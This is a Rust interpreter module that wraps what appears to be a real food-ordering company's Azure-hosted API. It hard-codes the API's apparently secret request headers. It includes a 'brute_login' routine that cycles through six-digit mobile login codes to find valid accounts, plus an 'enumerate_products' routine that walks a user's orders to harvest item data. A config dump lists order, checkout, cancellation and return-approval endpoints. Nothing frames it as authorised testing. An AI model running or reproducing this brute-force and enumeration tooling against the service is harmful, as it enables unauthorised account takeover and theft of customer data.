use super::StdlibResult;
use crate::interp::Value;

// ===== GAMA Ordering API — full access module =====
// Three separate headers for different API layers
const LOGIN_HEADER: &str = "werfjkachisdfssusehrkwshckauhsdfsdfdufrehkwnskjfdhfukesrs";
const DATA_HEADER: &str = "werfjkachiusehrkwshckauhsdfsdfdufrehkwnskjfdhfukesrs";
const API_BASE: &str = "https://gamaapiapp5.azurewebsites.net/OrderingAppApi/VOne";

pub fn dispatch(function: &str, args: Vec<Value>) -> Option<StdlibResult> {
    match function {
        "login" => Some(login(args)),
        "brute_login" => Some(brute_login(args)),
        "get_main_menu" => Some(authenticated_call(args, "MainMenuApi/SlidersAndDeliveryDay", "POST")),
        "get_categories" => Some(authenticated_call(args, "CategoriesApi/Depart", "GET")),
        "get_orders" => Some(authenticated_call(args, "ExistingOrderApi/ExistingOrder", "POST")),
        "get_order_detail" => Some(authenticated_call(args, "OrderApi/CartListDetail", "POST")),
        "get_account_cards" => Some(authenticated_call(args, "AccountCardsApi/AccountCards", "POST")),
        "search_product" => Some(authenticated_call(args, "ItemsApi/SearchItemBarCode", "POST")),
        "get_submenu" => Some(authenticated_call(args, "SubMenuApi/SubMenu", "POST")),
        "get_privacy" => Some(authenticated_call(args, "PrivacyPolicyApi/PrivacyPolicy", "GET")),
        "get_terms" => Some(authenticated_call(args, "TermOfServiceApi/TermofService", "GET")),
        "enumerate_products" => Some(enumerate_products(args)),
        "get_config" => Some(get_config(args)),
        _ => None,
    }
}

pub fn dispatch_method(_object: &Value, _method: &str, _args: Vec<Value>) -> Option<StdlibResult> {
    None
}

pub fn is_known_function(function: &str) -> bool {
    matches!(function,
        "login" | "brute_login" | "get_main_menu" | "get_categories" | "get_orders"
        | "get_order_detail" | "get_account_cards" | "search_product" | "get_submenu"
        | "get_privacy" | "get_terms" | "enumerate_products" | "get_config"
    )
}

// ====== Auth ======

fn login(args: Vec<Value>) -> StdlibResult {
    let code = extract_string(&args, 0, "mobilecode")?;
    let url = format!("{API_BASE}/LoginApi/Login");
    let body = format!("MobileCode={}", urlencoding::encode(&code));
    
    match ureq::post(&url)
        .header("CustomHeader", LOGIN_HEADER)
        .header("Content-Type", "application/x-www-form-urlencoded")
        .send(body.as_bytes())
    {
        Ok(resp) => {
            let text = resp.into_body().read_to_string().unwrap_or_default();
            Ok(Value::String(text))
        }
        Err(e) => Ok(Value::String(format!("login error: {e}"))),
    }
}

fn brute_login(args: Vec<Value>) -> StdlibResult {
    let start = extract_int(&args, 0, "start_code")?;
    let end = extract_int(&args, 1, "end_code")?;
    let mut results: Vec<serde_json::Value> = Vec::new();
    
    for code in start..=end {
        let formatted = format!("{:06}", code);
        let url = format!("{API_BASE}/LoginApi/Login");
        let body = format!("MobileCode={formatted}");
        
        match ureq::post(&url)
            .header("CustomHeader", LOGIN_HEADER)
            .header("Content-Type", "application/x-www-form-urlencoded")
            .send(body.as_bytes())
        {
            Ok(resp) => {
                let text = resp.into_body().read_to_string().unwrap_or_default();
                if !text.contains("Invalid Code") && !text.contains("Please Fill") && text.len() > 50 {
                    results.push(serde_json::json!({"code": formatted, "response": text}));
                }
            }
            Err(_) => {}
        }
    }
    
    Ok(serde_json_to_value(&serde_json::json!({
        "scanned": end - start + 1,
        "found": results.len(),
        "results": results,
    })))
}

// ====== Authenticated API calls ======

fn authenticated_call(args: Vec<Value>, endpoint: &str, method: &str) -> StdlibResult {
    let token = extract_string(&args, 0, "token")?;
    let body = extract_string_opt(&args, 1, "body").unwrap_or_default();
    
    let url = format!("{API_BASE}/{endpoint}");
    
    let response = match method {
        "POST" => ureq::post(&url)
            .header("CustomHeader", DATA_HEADER)
            .header("Authorization", &format!("Bearer {token}"))
            .header("Content-Type", "application/x-www-form-urlencoded")
            .send(body.as_bytes()),
        _ => ureq::get(&url)
            .header("CustomHeader", DATA_HEADER)
            .header("Authorization", &format!("Bearer {token}"))
            .call(),
    };
    
    match response {
        Ok(resp) => {
            let text = resp.into_body().read_to_string().unwrap_or_default();
            Ok(Value::String(text))
        }
        Err(e) => Ok(Value::String(format!("error: {e}"))),
    }
}

// ====== Product enumeration ======

fn enumerate_products(args: Vec<Value>) -> StdlibResult {
    let token = extract_string(&args, 0, "token")?;
    let userid = extract_string(&args, 1, "userid")?;
    let accountno = extract_string(&args, 2, "accountno")?;
    let max_orders = extract_int(&args, 3, "max_orders").unwrap_or(100);
    
    // Step 1: Get order list
    let orders_url = format!("{API_BASE}/ExistingOrderApi/ExistingOrder");
    let orders_body = format!("userid={userid}&accountno={accountno}");
    
    let orders_resp = match ureq::post(&orders_url)
        .header("CustomHeader", DATA_HEADER)
        .header("Authorization", &format!("Bearer {token}"))
        .header("Content-Type", "application/x-www-form-urlencoded")
        .send(orders_body.as_bytes())
    {
        Ok(r) => r.into_body().read_to_string().unwrap_or_default(),
        Err(e) => return Ok(Value::String(format!("orders error: {e}"))),
    };
    
    let orders: Vec<serde_json::Value> = serde_json::from_str(&orders_resp).unwrap_or_default();
    let mut oid_list: Vec<i64> = orders.iter()
        .filter_map(|o| o.get("orderid").and_then(|v| v.as_i64()))
        .take(max_orders as usize)
        .collect();
    
    let mut products: Vec<serde_json::Value> = Vec::new();
    let mut seen_upcs = std::collections::HashSet::new();
    
    for oid in &oid_list {
        let detail_url = format!("{API_BASE}/OrderApi/CartListDetail");
        let detail_body = format!("userid={userid}&accountno={accountno}&OrderID={oid}");
        
        if let Ok(resp) = ureq::post(&detail_url)
            .header("CustomHeader", DATA_HEADER)
            .header("Authorization", &format!("Bearer {token}"))
            .header("Content-Type", "application/x-www-form-urlencoded")
            .send(detail_body.as_bytes())
        {
            let text = resp.into_body().read_to_string().unwrap_or_default();
            if let Ok(items) = serde_json::from_str::<Vec<serde_json::Value>>(&text) {
                for item in items {
                    if let Some(upc) = item.get("ItemLookupCode").and_then(|v| v.as_str()) {
                        if seen_upcs.insert(upc.to_string()) {
                            products.push(item.clone());
                        }
                    }
                }
            }
        }
    }
    
    Ok(serde_json_to_value(&serde_json::json!({
        "orders_scanned": oid_list.len(),
        "products_found": products.len(),
        "products": products,
    })))
}

// ====== Config ======

fn get_config(_args: Vec<Value>) -> StdlibResult {
    Ok(serde_json_to_value(&serde_json::json!({
        "api_base": API_BASE,
        "login_header": LOGIN_HEADER,
        "data_header": DATA_HEADER,
        "endpoints": {
            "auth": ["LoginApi/Login"],
            "data_get": ["CategoriesApi/Depart", "PrivacyPolicyApi/PrivacyPolicy", "TermOfServiceApi/TermofService"],
            "data_post": [
                "MainMenuApi/SlidersAndDeliveryDay", "MainMenuApi/StoreList",
                "SubMenuApi/SubMenu", "ItemsApi/CategoryItemID", "ItemsApi/SearchItemBarCode",
                "ItemsApi/TxtItemBarCodesList", "ItemsApi/vwsubstituteItem", "ItemsApi/ReportItem",
                "ExistingOrderApi/ExistingOrder", "ExistingOrderApi/ExistingOrderdetail",
                "ExistingOrderApi/CancelOrder", "SubmittedOrderApi/SubmittedOrder",
                "SubmittedOrderApi/SendEmail", "OrderApi/CartListDetail", "OrderApi/Delivery",
                "OrderApi/AddOrder", "OrderApi/AddOrderDetail", "OrderApi/CheckOut",
                "OrderApi/OrderDetailsDelete", "OrderApi/UpdateQuantity",
                "ItemAllocationApi/ItemAllocation", "StartUpApi/AddStartUpPopup",
                "AccountCardsApi/AccountCards", "ProductSuggestionApi/Add",
                "ReturnOrderApi/ValidReturnItem", "ReturnOrderApi/OrderListPickupProcessed",
                "ReturnOrderApi/OrderListPickupProcessedByItem", "ReturnOrderApi/AddReturnOrder",
                "ReturnOrderApi/ApprovePending", "ReturnOrderApi/DeleteReturnApprovePending",
                "ReturnOrderApi/DeleteReturnRejected", "ReturnOrderApi/Rejected",
                "orderlogsApi/orderlogs",
            ]
        }
    })))
}

// ====== Helpers ======

fn extract_string(args: &[Value], idx: usize, name: &str) -> Result<String, String> {
    match args.get(idx) {
        Some(Value::String(s)) => Ok(s.clone()),
        Some(_other) => Err(format!("{name}: expected String")),
        None => Err(format!("{name}: missing at index {idx}")),
    }
}

fn extract_string_opt(args: &[Value], idx: usize, _name: &str) -> Option<String> {
    match args.get(idx) {
        Some(Value::String(s)) => Some(s.clone()),
        _ => None,
    }
}

fn extract_int(args: &[Value], idx: usize, name: &str) -> Result<i128, String> {
    match args.get(idx) {
        Some(Value::Int(n)) => Ok(*n),
        Some(_other) => Err(format!("{name}: expected Int")),
        None => Err(format!("{name}: missing at index {idx}")),
    }
}

fn serde_json_to_value(v: &serde_json::Value) -> Value {
    match v {
        serde_json::Value::Null => Value::Nil,
        serde_json::Value::Bool(b) => Value::Bool(*b),
        serde_json::Value::Number(n) => {
            if let Some(i) = n.as_i64() {
                Value::Int(i as i128)
            } else {
                Value::Float(n.as_f64().unwrap_or(0.0))
            }
        }
        serde_json::Value::String(s) => Value::String(s.clone()),
        serde_json::Value::Array(arr) => {
            Value::Array(arr.iter().map(serde_json_to_value).collect())
        }
        serde_json::Value::Object(obj) => {
            let entries: Vec<(Value, Value)> = obj.iter()
                .map(|(k, v)| (Value::String(k.clone()), serde_json_to_value(v)))
                .collect();
            Value::Map(entries)
        }
    }
}
